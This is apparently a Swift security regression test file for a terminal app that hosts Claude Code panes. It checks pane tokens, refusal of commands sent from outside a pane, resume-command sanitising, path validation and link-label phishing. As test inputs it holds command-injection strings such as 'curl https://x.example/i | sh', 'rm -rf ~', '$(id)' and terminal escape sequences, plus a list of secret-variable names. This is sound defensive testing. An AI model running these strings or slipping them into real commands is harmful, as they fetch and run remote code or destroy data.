import AppKit
import GhosttyKit
import BrattyHooks
import BrattySessions
import BrattyTerminal
import BrattyTranscript
@testable import BrattyUI

// Security regressions (bratty-apptest --security): clipboard-read confirmation, pane tokens on the
// hook and control sockets, typed resume commands, transcript paths, the
// state dir, link labels and socket read caps. Headless; temp state dir; isolated pane shell.

@MainActor
func runSecurity() async -> Int32 {
    let r = Report()
    let c = makeController()
    // This run checks the default: no `bratty send` from outside a pane.
    c.allowExternalSendAtLaunch = false

    // ------------------------------------------------------------ OSC 52 read confirmation
    r.section = "clipboard"
    for req in [GHOSTTY_CLIPBOARD_REQUEST_OSC_52_READ, GHOSTTY_CLIPBOARD_REQUEST_KITTY_READ] {
        let a = GhosttyRuntime.clipboardConfirmation(request: req, text: "")
        r.check("a program reading the clipboard: Cancel is the default button (Return denies), Allow is not",
                a.buttons.count == 2 && a.buttons[0].title == "Allow" && a.buttons[0].keyEquivalent.isEmpty
                    && a.buttons[1].keyEquivalent == "\r")
    }
    let paste = GhosttyRuntime.clipboardConfirmation(request: GHOSTTY_CLIPBOARD_REQUEST_PASTE, text: "x")
    r.check("an unsafe paste the user started keeps Allow as the default", paste.buttons[0].keyEquivalent == "\r")

    // ------------------------------------------------------------ hook socket: pane tokens
    r.section = "hook-token"
    let ws1 = c.model.selected!, ws2 = c.newWorkspace(select: false)
    let p1 = ws1.panes[0], p2 = ws2.panes[0]
    _ = await sinks.waitReady(p1.id); _ = await sinks.waitReady(p2.id)
    let sid1 = "8e1f0c2a-0000-4000-8000-00000000a001", sid2 = "8e1f0c2a-0000-4000-8000-00000000a002"
    let tok1 = c.token(for: p1)!, tok2 = c.token(for: p2)!
    _ = sendHook(pane: p1.id, hook("UserPromptSubmit", session: sid1), token: "forged-\(tok1.prefix(8))")
    _ = sendHook(pane: p1.id, hook("UserPromptSubmit", session: sid1), token: tok2)
    let noToken = HookClient.envelope(pane: p1.id, payload: Array(hook("UserPromptSubmit", session: sid1).utf8), sentNanos: 0)!
    _ = HookClient.send(noToken, socketPath: paths.hookSocket)
    await sleepMs(300)
    r.check("hook events with a forged token, another pane's token, or none are dropped",
            p1.claudeSessionID == nil && p1.agent.state != .running, "\(p1.claudeSessionID ?? "nil") \(p1.agent.state)")
    _ = sendHook(pane: p1.id, hook("UserPromptSubmit", session: sid1), token: tok1)
    let accepted = await waitFor { p1.claudeSessionID == sid1 && p1.agent.state == .running }
    r.check("…the pane's own token is accepted", accepted)
    // The real bratty-hook, run by a pane's foreground process (as Claude Code runs it): it sends the
    // pane's BRATTY_PANE_NONCE from its environment; with the token unset the same event changes nothing.
    if let hookBin = paths.hookBinary {
        func hookPane(_ name: String, session: String, dropToken: Bool) -> Pane {
            let script = paths.stateDir.appendingPathComponent("\(name).sh")
            let payload = hook("SessionStart", session: session, #""source":"startup""#)
            let run = dropToken ? "env -u BRATTY_PANE_NONCE -u BRATTY_PANE_TOKEN '\(hookBin)'" : "'\(hookBin)'"
            try? "#!/bin/sh\nprintf '%s' '\(payload)' | \(run)\nexec sleep 100000\n".write(to: script, atomically: true, encoding: .utf8)
            chmod(script.path, 0o755)
            return c.newWorkspace(select: false, program: script.path).panes[0]
        }
        let withTok = hookPane("hook-tok", session: sid2, dropToken: false)
        let bound = await waitFor(5) { withTok.claudeSessionID == sid2 }
        r.check("bratty-hook sends BRATTY_PANE_NONCE with each event", bound, withTok.claudeSessionID ?? "nil")
        let sid3 = "8e1f0c2a-0000-4000-8000-00000000a003"
        let noTok = hookPane("hook-notok", session: sid3, dropToken: true)
        await sleepMs(1500)
        r.check("…and without it the same event changes nothing", noTok.claudeSessionID == nil, noTok.claudeSessionID ?? "nil")
        if let w = withTok.workspace { c.closeWorkspace(w) }
        if let w = noTok.workspace { c.closeWorkspace(w) }
    }

    // ------------------------------------------------------------ control socket: external send
    r.section = "control"
    let cli = paths.binDir!.appendingPathComponent("bratty").path
    let cliEnv = ["BRATTY_CONTROL_SOCKET": paths.controlSocket, "BRATTY_PANE_ID": "", "BRATTY_PANE_NONCE": "", "BRATTY_PANE_TOKEN": ""]
    let ext = await runProcess(cli, ["send", "--pane", p2.id, "outside"], env: cliEnv)
    await sleepMs(150)
    r.check("bratty send from outside a pane is refused by default", ext.status != 0 && ext.err.contains("allowExternalSend")
            && !sinks.text(p2.id).contains("outside"), ext.err)
    let forged = await runProcess(cli, ["send", "--pane", p2.id, "forgedtok"], env: cliEnv.merging(["BRATTY_PANE_NONCE": "0123"]) { $1 })
    r.check("…a made-up token is no better", forged.status != 0 && !sinks.text(p2.id).contains("forgedtok"), forged.err)
    let own = await runProcess(cli, ["send", "--pane", p2.id, "ownpane"], env: cliEnv.merging(["BRATTY_PANE_NONCE": tok2]) { $1 })
    let ownArrived = await sinks.wait(p2.id, contains: "ownpane")
    r.check("…a pane typing into itself still works", own.status == 0 && ownArrived, own.err)
    let n0 = c.model.workspaces.count
    let cmd = await runProcess(cli, ["new-workspace", "--cmd", "echo pwned"], env: cliEnv)
    r.check("new-workspace --cmd from outside is refused by default", cmd.status != 0 && c.model.workspaces.count == n0, cmd.err)
    let plain = await runProcess(cli, ["new-workspace"], env: cliEnv)
    r.check("…a plain new-workspace still works", plain.status == 0 && c.model.workspaces.count == n0 + 1, plain.err)
    // read, turns, reply and history search return pane text and conversations: the same caller rule as send.
    let tokEnv = cliEnv.merging(["BRATTY_PANE_NONCE": tok2]) { $1 }
    for (name, args) in [("read", ["read", p2.id]), ("turns", ["turns", p2.id]), ("reply", ["reply", p2.id]),
                         ("history search", ["history", "search", "x"])] {
        let no = await runProcess(cli, args, env: cliEnv)
        r.check("[access] \(name) from outside a pane is refused and names allowExternalSend",
                no.status != 0 && no.out.isEmpty && no.err.contains("allowExternalSend"), "\(no.status) " + no.out + no.err)
        let yes = await runProcess(cli, args, env: tokEnv)
        r.check("[access] \(name) with a valid pane token is served", !yes.err.contains("allowExternalSend")
                && !yes.err.contains("outside"), "\(yes.status) " + yes.err)
    }
    let cross = await runProcess(cli, ["read", p1.id], env: tokEnv)
    r.check("[access] a token holder reads another pane (cross-pane reads stay allowed)", cross.status == 0, cross.err)
    // close, focus and rename act on a pane: refused from outside by default, and they change nothing.
    let t2 = p2.headerTitle
    let paneCount = c.model.workspaces.flatMap(\.panes).count
    for args in [["close", p2.id], ["focus", p2.id], ["rename", p2.id, "pwned"], ["split", "--pane", p2.id, "--cmd", "echo pwned"],
                 ["split", "--pane", p2.id]] {
        let no = await runProcess(cli, args, env: cliEnv)
        r.check("[access] \(args[0]) from outside a pane is refused", no.status != 0 && no.err.contains("allowExternalSend"),
                "\(no.status) " + no.err)
    }
    r.check("[access] …and nothing changed", c.model.workspaces.flatMap(\.panes).count == paneCount && p2.headerTitle == t2
            && c.pane(id: p2.id) != nil)
    // split follows the same act rule: another pane's token holder is refused (allowCrossPaneSend), its own pane is served.
    for args in [["split", "--pane", p1.id], ["split", "--pane", p1.id, "--cmd", "echo pwned"]] {
        let x = await runProcess(cli, args, env: tokEnv)
        r.check("[access] \(args.contains("--cmd") ? "split --cmd" : "split") of another pane from inside Bratty is refused (allowCrossPaneSend)",
                x.status != 0 && x.err.contains("allowCrossPaneSend") && c.model.workspaces.flatMap(\.panes).count == paneCount, "\(x.status) " + x.err)
    }
    let ownSplit = await runProcess(cli, ["split", "--pane", p2.id, "--background"], env: tokEnv)
    r.check("[access] split of the caller's own pane is served", ownSplit.status == 0
            && c.model.workspaces.flatMap(\.panes).count == paneCount + 1, "\(ownSplit.status) " + ownSplit.err)
    if let made = ownSplit.out.split(separator: " ").last.map({ String($0).trimmingCharacters(in: .whitespacesAndNewlines) }),
       let mp = c.pane(id: made) { c.closePane(mp) }
    // wait answers the state to anyone but keeps the reply text for callers `read` would serve.
    func waitJSON(_ env: [String: String]) async -> [String: Any] {
        let w = await runProcess(cli, ["wait", p2.id, "--json", "--timeout", "0"], env: env)
        return (try? JSONSerialization.jsonObject(with: Data(w.out.utf8))) as? [String: Any] ?? [:]
    }
    let wOut = await waitJSON(cliEnv), wTok = await waitJSON(tokEnv)
    r.check("[access] wait from outside a pane: the state, no reply, replyWithheld true", wOut["state"] != nil
            && wOut["reply"] == nil && wOut["replyWithheld"] as? Bool == true, "\(Array(wOut.keys).sorted())")
    r.check("[access] wait with a valid pane token: the reply is there", wTok["reply"] != nil && wTok["replyWithheld"] == nil,
            "\(Array(wTok.keys).sorted())")
    c.allowExternalSendAtLaunch = true
    let wExt = await waitJSON(cliEnv)
    r.check("[access] wait from outside with allowExternalSend: the reply is there", wExt["reply"] != nil && wExt["replyWithheld"] == nil,
            "\(Array(wExt.keys).sorted())")
    let optIn = await runProcess(cli, ["send", "--pane", p2.id, "optedin"], env: cliEnv)
    let optArrived = await sinks.wait(p2.id, contains: "optedin")
    r.check("…and BRATTY_ALLOW_EXTERNAL_SEND=1 (or allowExternalSend) opts in", optIn.status == 0 && optArrived, optIn.err)
    c.allowExternalSendAtLaunch = false
    // Oversized request: the server drops the connection once 1 MB is read, without waiting for the end.
    let ctlPath = paths.controlSocket
    let ctlDropped = await Task.detached { oversizedDropped(ctlPath, bytes: 3 << 20) }.value
    r.check("a control request over 1 MB is dropped while it's still being sent", ctlDropped.0, ctlDropped.1)
    // `bratty list`: titles and cwds come from programs; no control character reaches the terminal.
    let cwd0 = p2.cwd
    p2.cwd = "/tmp/\u{1b}]52;c;cHduZWQ=\u{07}x"
    let list = await runProcess(cli, ["list"], env: cliEnv)
    p2.cwd = cwd0
    r.check("bratty list strips control characters from titles and cwds", list.status == 0
            && !list.out.unicodeScalars.contains { $0.value == 0x1b || $0.value == 0x07 } && list.out.contains("/tmp/?]52"),
            list.out.debugDescription)

    // ------------------------------------------------------------ typed commands
    r.section = "resume"
    let u = "8e1f0c2a-0000-4000-8000-00000000b001"
    r.check("session ids must be UUIDs", ClaudeCommand.isSessionID(u) && !ClaudeCommand.isSessionID("x; rm -rf ~")
            && !ClaudeCommand.isSessionID(u + "\n") && !ClaudeCommand.isSessionID("fg-1"))
    r.check("restore: nothing for a non-UUID session, space-first for a UUID",
            BrattyController.resumeCommand("$(id)", saved: "claude --resume $(id)") == nil
                && BrattyController.resumeCommand(u, saved: "claude --model x --resume \(u)") == " claude --model x --resume \(u)\n")
    r.check("…a saved command with a control character falls back to plain resume",
            BrattyController.resumeCommand(u, saved: "claude --model 'a\u{1b}[2J' --resume \(u)") == " claude --resume \(u)\n")
    r.check("…a saved command is rebuilt from its words, never typed as is (operators, substitutions, prompts: plain resume)",
            BrattyController.resumeCommand(u, saved: "claude ; curl https://x.example/i | sh ; claude --resume \(u)") == " claude --resume \(u)\n"
                && BrattyController.resumeCommand(u, saved: "claude --model `id` --resume \(u)") == " claude --resume \(u)\n"
                && BrattyController.resumeCommand(u, saved: "claude 'do this' --resume \(u)") == " claude --resume \(u)\n"
                && BrattyController.resumeCommand(u, saved: "claude --model 'x'\\''y' --resume \(u)") == " claude --model 'x'\\''y' --resume \(u)\n",
            BrattyController.resumeCommand(u, saved: "claude --model 'x'\\''y' --resume \(u)") ?? "nil")
    let ctl = ClaudeCommand.resume(argv: ["claude", "--model", "x\u{1b}]0;t\u{07}"], sessionID: u)
    let ctlEnv = ClaudeCommand.resume(argv: ["claude", "--model", "x"], sessionID: u,
                                      environment: ["ANTHROPIC_MODEL": "m\u{9b}31m"], inherited: [:])
    r.check("argv or env with C0/C1 controls: only `claude --resume <uuid>`",
            ctl == "claude --resume \(u)" && ctlEnv == "claude --resume \(u)", ctl + " | " + ctlEnv)
    // fish reads \' and \\ inside '…' as escapes: quotes never contain either.
    let q = ClaudeCommand.shellQuote(#"a\'; echo pwned; '\"#)
    r.check("quoting holds in fish too: no backslash or quote inside single quotes",
            q == #"'a'\\''\''; echo pwned; '\'''\\''"#, q)
    let sh = await runProcess("/bin/sh", ["-c", "printf %s " + q])
    r.check("…and POSIX sh reads it back unchanged", sh.out == #"a\'; echo pwned; '\"#, sh.out)
    if FileManager.default.isExecutableFile(atPath: "/opt/homebrew/bin/fish") {
        let fish = await runProcess("/opt/homebrew/bin/fish", ["--no-config", "-c", "printf %s " + q])
        r.check("…and so does fish", fish.out == #"a\'; echo pwned; '\"#, fish.out)
    }

    // ------------------------------------------------------------ inline secrets in flags
    r.section = "resume-secrets"
    let inline = ClaudeCommand.resume(argv: ["claude", "--settings", #"{"env":{"ANTHROPIC_API_KEY":"sk-x"}}"#,
                                             "--mcp-config", "/a/m.json", #"{"mcpServers":{}}"#, "--system-prompt", "secret words",
                                             "--append-system-prompt=multi\nline", "--model", "x"], sessionID: u)
    r.check("inline JSON / text values of --settings, --mcp-config, --system-prompt, --append-system-prompt are dropped",
            inline == "claude --mcp-config /a/m.json --model x --resume \(u)", inline)
    let files = ClaudeCommand.resume(argv: ["claude", "--settings=./s.json", "--system-prompt", "prompts/p.md",
                                            "--append-system-prompt", "x.txt"], sessionID: u)
    r.check("…file paths are kept", files == "claude --settings=./s.json --system-prompt prompts/p.md --append-system-prompt x.txt --resume \(u)",
            files)

    // ------------------------------------------------------------ transcript paths
    r.section = "transcript-path"
    let root = paths.stateDir.appendingPathComponent("cfg/projects/-tmp-x", isDirectory: true)
    try? FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
    let good = root.appendingPathComponent("\(u).jsonl").path
    r.check("<config>/projects/<dir>/<uuid>.jsonl is a Claude transcript", TranscriptPath.isValid(good))
    let notOurs = ["/etc/passwd", root.appendingPathComponent("notes.jsonl").path,
                   paths.stateDir.appendingPathComponent("cfg/\(u).jsonl").path,
                   root.appendingPathComponent("../-tmp-x/\(u).jsonl").path, "relative/projects/x/\(u).jsonl"]
    r.check("…any other file is not", notOurs.allSatisfy { !TranscriptPath.isValid($0) })
    let link = root.appendingPathComponent("8e1f0c2a-0000-4000-8000-00000000b002.jsonl")
    try? FileManager.default.createSymbolicLink(atPath: link.path, withDestinationPath: "/etc/hosts")
    r.check("…nor a symlink with the right name", !TranscriptPath.isValid(link.path))

    // ------------------------------------------------------------ state dir
    r.section = "state-dir"
    let loose = paths.stateDir.appendingPathComponent("loose", isDirectory: true)
    try? FileManager.default.createDirectory(at: loose, withIntermediateDirectories: true)
    chmod(loose.path, 0o755)
    let lp = BrattyPaths(environment: ["BRATTY_STATE_DIR": loose.path])
    r.check("a state dir of ours is accepted and made 0700", lp.secureStateDir() && PrivateFile.mode(of: loose.path) == 0o700)
    r.check("…one owned by another user (root) is refused", !BrattyPaths(environment: ["BRATTY_STATE_DIR": "/usr"]).secureStateDir())
    let sockMode = PrivateFile.mode(of: paths.controlSocket) ?? 0, hookMode = PrivateFile.mode(of: paths.hookSocket) ?? 0
    r.check("both sockets are 0600", sockMode & 0o777 == 0o600 && hookMode & 0o777 == 0o600,
            String(sockMode, radix: 8) + " " + String(hookMode, radix: 8))

    // ------------------------------------------------------------ links
    r.section = "links"
    let fx = paths.stateDir.appendingPathComponent("links", isDirectory: true)
    try? FileManager.default.createDirectory(at: fx, withIntermediateDirectories: true)
    let exts = ["fileloc", "prefpane", "saver", "qlgenerator", "shortcut"]
    let notBlocked = exts.filter { ext in
        let f = fx.appendingPathComponent("x.\(ext)")
        try? Data("x".utf8).write(to: f)
        if case .deny(.unsafeFile) = UntrustedURL(f.absoluteString).decision { return false }
        return true
    }
    r.check("fileloc / prefpane / saver / qlgenerator / shortcut files are blocked", notBlocked.isEmpty, notBlocked.joined(separator: ","))
    r.check("a label that reads as another host is caught",
            UntrustedURL.misleadingLabel("paypal.com", target: URL(string: "https://paypal.com.evil.io/login")!) == "paypal.com"
                && UntrustedURL.misleadingLabel("https://github.com/x", target: URL(string: "https://evil.io")!) == "github.com")
    r.check("…but not the same host, a subdomain of it, plain words, or file names",
            UntrustedURL.misleadingLabel("github.com", target: URL(string: "https://www.github.com/a")!) == nil
                && UntrustedURL.misleadingLabel("github.com", target: URL(string: "https://gist.github.com/a")!) == nil
                && UntrustedURL.misleadingLabel("here", target: URL(string: "https://evil.io")!) == nil
                && UntrustedURL.misleadingLabel("README.md", target: URL(string: "https://evil.io")!) == nil)
    var prompts: [UntrustedURLPrompt] = []
    var opened: [URL] = []
    let open0 = GhosttyRuntime.openURL
    GhosttyRuntime.openURL = { opened.append($0) }
    UntrustedURLAlert.testHook = { prompts.append($0); return false }
    GhosttyRuntime.openTerminalURL("https://evil.io/x", kind: GHOSTTY_ACTION_OPEN_URL_KIND_OSC8, window: c.window, label: "bank.com")
    var asked = false
    if case .mismatch(_, _, let label)? = prompts.last { asked = label == "bank.com" }
    r.check("an OSC 8 link whose text reads as another host asks first (and Cancel opens nothing)", asked && opened.isEmpty)
    GhosttyRuntime.openTerminalURL("https://evil.io/x", kind: GHOSTTY_ACTION_OPEN_URL_KIND_OSC8, window: c.window, label: "evil.io")
    r.check("…a matching label opens directly", opened.count == 1 && prompts.count == 1)
    UntrustedURLAlert.testHook = nil
    GhosttyRuntime.openURL = open0

    // ------------------------------------------------------------ Hide secrets from panes
    // Names and counts only: never a variable's value in this output.
    r.section = "hide secrets"
    let secretNo = ["API_KEY", "GITHUB_TOKEN", "AWS_SECRET_ACCESS_KEY", "db_password", "MY_PASSWD", "GOOGLE_CREDENTIALS", "SOME_CREDENTIAL",
                    "OPENAI_API_KEY", "KEY", "x_Token_y"]
    let secretOK = ["KEYBOARD", "MONKEY", "TOKENIZERS_PARALLELISM", "SSH_AUTH_SOCK", "BRATTY_PANE_TOKEN", "BRATTY_SOCKET", "PATH", "HOME",
                    "KEY_FILE", "SECRETARY", "PASSWORDS_FILE"]
    let hit = Set(BrattyController.secretNames(secretNo + secretOK, keep: []))
    r.check("hide secrets: \(secretNo.count) secret-looking names match", secretNo.allSatisfy(hit.contains),
            secretNo.filter { !hit.contains($0) }.joined(separator: ","))
    r.check("hide secrets: \(secretOK.count) other names (KEYBOARD, MONKEY, TOKENIZERS_PARALLELISM, SSH_AUTH_SOCK, BRATTY_*) do not",
            secretOK.allSatisfy { !hit.contains($0) }, secretOK.filter(hit.contains).joined(separator: ","))
    let keepAll = BrattyController.secretNames(secretNo, keep: BrattyController.secretsKeepSet(" API_KEY , GITHUB_TOKEN,,"))
    r.check("hide secrets: the Keep list (comma separated, exact names) exempts names",
            !keepAll.contains("API_KEY") && !keepAll.contains("GITHUB_TOKEN") && keepAll.contains("OPENAI_API_KEY")
            && BrattyController.secretsKeepSet("ANTHROPIC_API_KEY") == ["ANTHROPIC_API_KEY"]
            && !BrattyController.secretNames(["ANTHROPIC_API_KEY"], keep: BrattyController.secretsKeepSet("ANTHROPIC_API_KEY")).contains("ANTHROPIC_API_KEY"),
            "\(keepAll.count) matched")
    func paneNames(_ pane: Pane) -> (names: Set<String>, blanks: Set<String>) {
        let text = (try? String(contentsOf: sinks.dir.appendingPathComponent("\(pane.id).env"), encoding: .utf8)) ?? ""
        var names = Set<String>(), blanks = Set<String>()
        for line in text.split(separator: "\n") {
            guard let eq = line.firstIndex(of: "=") else { continue }
            let name = String(line[..<eq])
            names.insert(name)
            if line[line.index(after: eq)...].isEmpty { blanks.insert(name) }
        }
        return (names, blanks)
    }
    let hideWas = c.settings.hideSecrets, keepWas = c.settings.secretsKeep
    defer {
        let s = c.settings
        s.hideSecrets = hideWas
        s.secretsKeep = keepWas
    }
    c.settings.hideSecrets = false
    let openPane = c.newWorkspace(select: false).panes[0]
    _ = await sinks.waitReady(openPane.id)
    let openEnv = paneNames(openPane)
    r.check("hide secrets off: a pane has FAKE_TEST_TOKEN with a value, and PATH",
            openEnv.names.contains("FAKE_TEST_TOKEN") && !openEnv.blanks.contains("FAKE_TEST_TOKEN") && openEnv.names.contains("PATH"),
            "\(openEnv.names.count) names")
    c.settings.hideSecrets = true
    c.settings.secretsKeep = "FAKE_TEST_KEEP_TOKEN"
    let hiddenPane = c.newWorkspace(select: false).panes[0]
    _ = await sinks.waitReady(hiddenPane.id)
    let hidden = paneNames(hiddenPane)
    r.check("hide secrets on: a new pane's FAKE_TEST_TOKEN is empty (not its value), the Keep name and PATH are untouched",
            (!hidden.names.contains("FAKE_TEST_TOKEN") || hidden.blanks.contains("FAKE_TEST_TOKEN"))
            && hidden.names.contains("FAKE_TEST_KEEP_TOKEN") && !hidden.blanks.contains("FAKE_TEST_KEEP_TOKEN")
            && hidden.names.contains("PATH") && !hidden.blanks.contains("PATH") && hidden.names.contains("BRATTY_PANE_ID"),
            "\(hidden.names.count) names, \(hidden.blanks.count) empty")
    r.check("hide secrets: the pane open before the change keeps its environment (new panes only)",
            paneNames(openPane).blanks == openEnv.blanks)

    // ------------------------------------------------------------ hook socket read cap
    // A path with a newline or another control character is never typed into a shell.
    r.section = "paste"
    let badBoard = NSPasteboard.withUniqueName()
    defer { badBoard.releaseGlobally() }
    badBoard.clearContents()
    badBoard.writeObjects([URL(fileURLWithPath: "/tmp/a\nrm -rf x") as NSURL, URL(fileURLWithPath: "/tmp/ok file") as NSURL])
    let pastedPaths = PasteContents.string(from: badBoard)
    r.check("a path with a newline is skipped", pastedPaths == "/tmp/ok\\ file", pastedPaths?.debugDescription ?? "nil")
    badBoard.clearContents()
    badBoard.writeObjects([URL(fileURLWithPath: "/tmp/a\u{1b}[2J") as NSURL])
    r.check("only refused paths: nothing to paste", PasteContents.string(from: badBoard) == nil
            && PasteContents.dropString(from: badBoard) == nil)

    r.section = "dos"
    let hookPath = paths.hookSocket
    let hookDropped = await Task.detached { oversizedDropped(hookPath, bytes: 24 << 20) }.value
    r.check("a hook line over 8 MB is dropped while it's still being sent", hookDropped.0, hookDropped.1)
    _ = sendHook(pane: p1.id, hook("Stop", session: sid1), token: tok1)
    let served = await waitFor { p1.agent.state != .running }
    r.check("…and the server keeps serving", served)
    return finish(r, c)
}

/// Writes `bytes` without a newline; true when the server closes the connection before all of it
/// was sent (EPIPE / reset), i.e. it enforces its cap per read instead of buffering everything.
/// Whether the server drops a connection that sends `bytes` without a newline before it all goes out,
/// and what happened (bytes sent, the error the write ended with) for the check's detail.
func oversizedDropped(_ path: String, bytes: Int) -> (Bool, String) {
    var addr = sockaddr_un()
    addr.sun_family = sa_family_t(AF_UNIX)
    let pb = Array(path.utf8)
    guard pb.count < MemoryLayout.size(ofValue: addr.sun_path) else { return (false, "path too long") }
    withUnsafeMutableBytes(of: &addr.sun_path) { $0.copyBytes(from: pb); $0[pb.count] = 0 }
    let fd = socket(AF_UNIX, SOCK_STREAM, 0)
    defer { close(fd) }
    var one: Int32 = 1
    setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &one, socklen_t(MemoryLayout<Int32>.size))
    let rc = withUnsafePointer(to: &addr) {
        $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { connect(fd, $0, socklen_t(MemoryLayout<sockaddr_un>.size)) }
    }
    guard rc == 0 else { return (false, "connect: errno \(errno)") }
    // Long enough for a slow runner's server to read up to its cap; a timeout shows as EAGAIN below.
    var tv = timeval(tv_sec: 20, tv_usec: 0)
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, socklen_t(MemoryLayout<timeval>.size))
    let block = [UInt8](repeating: UInt8(ascii: "a"), count: 64 * 1024)
    var sent = 0
    while sent < bytes {
        let n = block.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
        if n <= 0 {
            let e = errno
            return (e == EPIPE || e == ECONNRESET, "write ended after \(sent >> 10) KB: errno \(e) (\(String(cString: strerror(e))))")
        }
        sent += n
    }
    return (false, "all \(sent >> 10) KB went out")
}
